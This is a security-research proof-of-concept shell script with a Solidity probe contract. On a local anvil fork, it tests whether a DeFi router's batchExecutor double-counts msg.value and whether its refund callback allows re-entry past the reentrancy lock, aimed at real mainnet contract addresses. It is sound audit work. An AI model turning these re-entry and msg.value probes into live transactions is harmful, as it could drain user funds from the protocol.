#!/usr/bin/env bash
# s2v_batch_msgvalue_poc — is the router's batchExecutor msg.value accounting bounded?
#
# batchExecutor(bytes[] calls) is payable, nonReentrant, and every item is a raw
# implementation.functionDelegateCall(calls[i]), so each item sees the FULL batch msg.value
# while the only real funding is the router's ETH balance. Items that validate msg.value
# (AmmPoolsServiceWeEth ETH branch: `msg.value != inputAssetAmount`) therefore validate the
# batch total, not the amount they actually consume.
#
# A) msg.value 0.2, two stETH provideLiquidityEth(0.1)      -> expect 0.2 deposited, 0 refund
# B) msg.value 0.1, two stETH provideLiquidityEth(0.1)      -> expect atomic revert StEthSubmitFailed
# C1) msg.value 0.1, [weETH ETH 0.1, stETH ETH 0.1]         -> expect revert
# C2) msg.value 0.1, [stETH ETH 0.1, weETH ETH 0.1]         -> expect revert
# D) msg.value 0.15, [stETH ETH 0.1, stETH-stETH 0.05]      -> expect 0.05 ETH refunded
# E) batch refund callback: is it a lock-release escape point (extends S18/M-043)?
#    control = nested state-changing call straight away (expect IPOR_016)
#    attack  = routed VIEW call first, then the same nested call
#
# READ-ONLY: anvil fork of a public RPC + eth_call/eth_getBalance. No mainnet tx.
# usage: bash batch-msgvalue-probe.sh [pin_block]
set -u
export PATH="$HOME/.foundry/bin:$PATH"
PIN="${1:-$(cat /tmp/pin 2>/dev/null || echo 26704570)}"
FORK_RPC="${FORK_RPC:-https://ethereum-rpc.publicnode.com}"
WORK="${WORK:-/tmp/batchprobe}"
PORT="${PORT:-8547}"
ROUTER=0x16d104009964e694761C0bf09d7Be49B7E3C26fd
STETH=0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84
IPSTETH=0xc40431b6C510AeB45Fbb5e21E40D49F12b0c1F0c
WEETH=0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee
ETH=0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE
R="http://127.0.0.1:$PORT"

say() { printf '%s\n' "$*"; }
newkey() { cast wallet new --json | python3 -c 'import json,sys; d=json.load(sys.stdin); d=d[0] if isinstance(d,list) else d["data"][0]; print(d["private_key"], d["address"])'; }
bal() { cast balance --rpc-url "$R" "$1"; }
ipb() { cast call --rpc-url "$R" "$IPSTETH" "balanceOf(address)(uint256)" "$1"; }

rm -rf "$WORK"; mkdir -p "$WORK/src"
cat > "$WORK/foundry.toml" <<'TOML'
[profile.default]
src = "src"
out = "out"
libs = []
solc_version = "0.8.26"
optimizer = false
TOML
cat > "$WORK/src/BatchProbe.sol" <<'SOL'
// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

/// @notice Entered by the router's batch refund; tries a nested state-changing call.
contract BatchProbe {
    address constant ROUTER = 0x16d104009964e694761C0bf09d7Be49B7E3C26fd;
    address constant STETH  = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;

    uint8   public mode;      // 1 = routed view first, 2 = control
    bool    public seen;
    bool    public viewOk;
    bytes   public viewRet;
    uint256 public gasAtRefund;
    uint256 public gasAfterView;
    bool    public viewOk2;
    bytes   public viewRet2;
    bool    public innerOk;
    bytes   public innerRet;
    uint256 public refundEth;
    uint256 public spent;

    event Refund(uint256 amount, uint256 gasLeft);
    event Inner(bool ok, bytes ret);

    function setMode(uint8 m) external { mode = m; }

    function run(uint256 ethAmount) external payable {
        seen = false; viewOk = false; innerOk = false; viewRet = ""; viewRet2 = ""; viewOk2 = false;
        bytes[] memory calls = new bytes[](1);
        calls[0] = abi.encodeWithSignature("provideLiquidityEth(address,uint256)", address(this), ethAmount);
        (bool ok, bytes memory r) = ROUTER.call{value: msg.value}(
            abi.encodeWithSignature("batchExecutor(bytes[])", calls));
        require(ok, string(r));
    }

    receive() external payable {
        refundEth += msg.value;
        gasAtRefund = gasleft();
        emit Refund(msg.value, gasleft());
        if (seen || msg.value < 0.005 ether) return;
        seen = true;
        if (mode == 1) {
            (viewOk, viewRet) = ROUTER.call(abi.encodeWithSignature("getIpTokenExchangeRate(address)", STETH));
            gasAfterView = gasleft();
            (viewOk2, viewRet2) = ROUTER.staticcall(abi.encodeWithSignature("getIpTokenExchangeRate(address)", STETH));
        }
        if (mode == 4) {   // plain re-entry with empty calldata (router.receive)
            (viewOk, viewRet) = ROUTER.call("");
            gasAfterView = gasleft();
            return;
        }
        if (mode == 5) {   // routed view with an explicit gas cap (standalone cost 207k)
            (viewOk, viewRet) = ROUTER.call{gas: 300000}(abi.encodeWithSignature("getIpTokenExchangeRate(address)", STETH));
            gasAfterView = gasleft();
            return;
        }
        if (mode == 6) {   // routed view with a 300k cap, then the nested state-changing call
            (viewOk, viewRet) = ROUTER.call{gas: 300000}(abi.encodeWithSignature("getIpTokenExchangeRate(address)", STETH));
            gasAfterView = gasleft();
            uint256 inner = 0.005 ether;
            spent = inner;
            (innerOk, innerRet) = ROUTER.call{value: inner}(
                abi.encodeWithSignature("provideLiquidityEth(address,uint256)", address(this), inner));
            emit Inner(innerOk, innerRet);
            return;
        }
        if (mode == 3) {
            (viewOk, viewRet) = ROUTER.staticcall(abi.encodeWithSignature("getIpTokenExchangeRate(address)", STETH));
            gasAfterView = gasleft();
            return;
        }
        uint256 inner = 0.005 ether;
        spent = inner;
        (innerOk, innerRet) = ROUTER.call{value: inner}(
            abi.encodeWithSignature("provideLiquidityEth(address,uint256)", address(this), inner));
        emit Inner(innerOk, innerRet);
    }
}
SOL

cd "$WORK" && forge build -q || { say "BUILD FAILED"; exit 2; }

anvil --fork-url "$FORK_RPC" --fork-block-number "$PIN" --port "$PORT" --silent --code-size-limit 100000 >/dev/null 2>&1 &
APID=$!
trap 'kill $APID 2>/dev/null' EXIT
for i in $(seq 1 60); do cast chain-id --rpc-url "$R" >/dev/null 2>&1 && break; sleep 0.5; done

say "PIN $PIN fork-chain $(cast chain-id --rpc-url $R) routerETH $(bal $ROUTER) ipstETH.supply $(cast call --rpc-url $R $IPSTETH 'totalSupply()(uint256)')"

# fresh keys per value case (M-027/METHOD: never reuse a sender across evm_revert)
enc1() { cast calldata "provideLiquidityEth(address,uint256)" "$1" "$2"; }
encS() { cast calldata "provideLiquidityStEth(address,uint256)" "$1" "$2"; }
encW() { cast calldata "provideLiquidity(address,address,address,uint256)" "$WEETH" "$ETH" "$1" "$2"; }

fund() { cast rpc --rpc-url "$R" anvil_setBalance "$1" 0x56bc75e2d63100000 >/dev/null; }   # 100 ETH

say "--- A: msg.value 0.2, two stETH ETH items of 0.1 ---"
read -r K1 A1 <<<"$(newkey)"; read -r K2 A2 <<<"$(newkey)"; fund "$A1"
CALLS_A="[$(enc1 $A1 100000000000000000),$(enc1 $A2 100000000000000000)]"
before_t=$(cast call --rpc-url "$R" $STETH "balanceOf(address)(uint256)" 0xBAca686a9b04B4A4C1E4c8c8A4A5Bd4bD6B7fA5e 2>/dev/null || echo 0)
TX_A=$(cast send --rpc-url "$R" --private-key "$K1" --value 200000000000000000 --gas-limit 3000000 --json \
  "$ROUTER" "batchExecutor(bytes[])" "$CALLS_A" 2>&1)
say "A.status $(python3 -c "import json,sys;d=json.loads(sys.argv[1]);print(d['status'])" "$TX_A" 2>/dev/null || echo "REVERT: $(printf '%s' "$TX_A" | tr -d '\n' | cut -c1-300)")"
say "A.mint b1 $(ipb $A1)  b2 $(ipb $A2)  routerETH $(bal $ROUTER)  callerETH $(bal $A1) (gas only)"
say "A.logs $(python3 -c "
import json,sys
d=json.loads(sys.argv[1])
for l in d['logs']:
    print(l['address'].lower()[:10], l['topics'][0][:10], l['data'][:90], sep='|')
" "$TX_A" 2>/dev/null | head -8)"

say "--- B: msg.value 0.1, two stETH ETH items of 0.1 (expect atomic revert) ---"
read -r K3 A3 <<<"$(newkey)"; fund "$A3"
CALLS_B="[$(enc1 $A3 100000000000000000),$(enc1 $A3 100000000000000000)]"
OUT_B=$(cast call --rpc-url "$R" --from "$A3" --value 100000000000000000 \
  "$ROUTER" "batchExecutor(bytes[])" "$CALLS_B" 2>&1)
say "B.result $(printf '%s' "$OUT_B" | tr '\n' ' ' | cut -c1-300)"
say "B.decoded $(cast 4byte-decode "$(printf '%s' "$OUT_B" | grep -oE '0x[0-9a-fA-F]{8,}' | head -1)" 2>/dev/null | tr '\n' ' ' | cut -c1-300)"
say "B.mint $(ipb $A3)  routerETH $(bal $ROUTER)"

say "--- C1: msg.value 0.1, [weETH ETH 0.1, stETH ETH 0.1] ---"
read -r K4 A4 <<<"$(newkey)"; fund "$A4"
CALLS_C1="[$(encW $A4 100000000000000000),$(enc1 $A4 100000000000000000)]"
OUT_C1=$(cast call --rpc-url "$R" --from "$A4" --value 100000000000000000 \
  "$ROUTER" "batchExecutor(bytes[])" "$CALLS_C1" 2>&1)
say "C1.result $(printf '%s' "$OUT_C1" | tr '\n' ' ' | cut -c1-300)"
say "C1.decoded $(cast 4byte-decode "$(printf '%s' "$OUT_C1" | grep -oE '0x[0-9a-fA-F]{8,}' | head -1)" 2>/dev/null | tr '\n' ' ' | cut -c1-300)"
say "C1.routerETH $(bal $ROUTER)"

say "--- C2: msg.value 0.1, [stETH ETH 0.1, weETH ETH 0.1] ---"
read -r K5 A5 <<<"$(newkey)"; fund "$A5"
CALLS_C2="[$(enc1 $A5 100000000000000000),$(encW $A5 100000000000000000)]"
OUT_C2=$(cast call --rpc-url "$R" --from "$A5" --value 100000000000000000 \
  "$ROUTER" "batchExecutor(bytes[])" "$CALLS_C2" 2>&1)
say "C2.result $(printf '%s' "$OUT_C2" | tr '\n' ' ' | cut -c1-300)"
say "C2.decoded $(cast 4byte-decode "$(printf '%s' "$OUT_C2" | grep -oE '0x[0-9a-fA-F]{8,}' | head -1)" 2>/dev/null | tr '\n' ' ' | cut -c1-300)"
say "C2.routerETH $(bal $ROUTER)"

say "--- D: msg.value 0.2, [stETH ETH 0.1, stETH ETH 0.05] (expect 0.05 refund) ---"
read -r K6 A6 <<<"$(newkey)"; fund "$A6"
e0=$(bal "$A6")
CALLS_D="[$(enc1 $A6 100000000000000000),$(enc1 $A6 50000000000000000)]"
TX_D=$(cast send --rpc-url "$R" --private-key "$K6" --value 200000000000000000 --gas-limit 4000000 --json \
  "$ROUTER" "batchExecutor(bytes[])" "$CALLS_D" 2>&1)
say "D.status $(python3 -c "import json,sys;d=json.loads(sys.argv[1]);print(d['status'], 'gasUsed', int(d['gasUsed'],16))" "$TX_D" 2>/dev/null || echo "REVERT: $(printf '%s' "$TX_D" | tr '\n' ' ' | cut -c1-300)")"
e1=$(bal "$A6")
say "D.mint $(ipb $A6)  callerETH before $e0 after $e1 delta $((e1-e0))  routerETH $(bal $ROUTER)"

say "--- E: batch refund callback = lock-release escape point? ---"
say "E.viewEstimate $(cast estimate --rpc-url $R $ROUTER 'getIpTokenExchangeRate(address)' $STETH 2>&1 | tail -1)"
read -r K9 A9 <<<"$(newkey)"; fund "$A9"
for M in ${EMODES:-3 2 1}; do
  PROBE=$(forge create --rpc-url "$R" --private-key "$K9" --broadcast --gas-limit 3000000 src/BatchProbe.sol:BatchProbe 2>&1 | grep -oE 'Deployed to: 0x[0-9a-fA-F]{40}' | awk '{print $3}')
  say "E.mode$M probe $PROBE"
  cast send --rpc-url "$R" --private-key "$K9" --gas-limit 200000 "$PROBE" "setMode(uint8)" "$M" >/dev/null
  OUT_E=$(cast send --rpc-url "$R" --private-key "$K9" --value 110000000000000000 --gas-limit "${EGAS:-4000000}" \
    "$PROBE" "run(uint256)" 100000000000000000 2>&1)
  st=$(printf '%s' "$OUT_E" | grep -oE 'status +[0-9a-fx]+' | head -1)
  say "E.mode$M $st"
  say "E.mode$M refundEth $(cast call --rpc-url $R $PROBE 'refundEth()(uint256)') seen $(cast call --rpc-url $R $PROBE 'seen()(bool)') viewOk $(cast call --rpc-url $R $PROBE 'viewOk()(bool)') innerOk $(cast call --rpc-url $R $PROBE 'innerOk()(bool)')"
  say "E.mode$M gasAtRefund $(cast call --rpc-url $R $PROBE 'gasAtRefund()(uint256)') gasAfterView $(cast call --rpc-url $R $PROBE 'gasAfterView()(uint256)') viewOk2 $(cast call --rpc-url $R $PROBE 'viewOk2()(bool)') viewRet2 $(cast call --rpc-url $R $PROBE 'viewRet2()(bytes)' | cut -c1-140)"
  say "E.mode$M viewRet $(cast call --rpc-url $R $PROBE 'viewRet()(bytes)' | cut -c1-200)"
  say "E.mode$M innerRet $(cast call --rpc-url $R $PROBE 'innerRet()(bytes)' | cut -c1-200)"
  say "E.mode$M probe.ipstETH $(ipb $PROBE) routerETH $(bal $ROUTER)"
done
say "--- END ---"
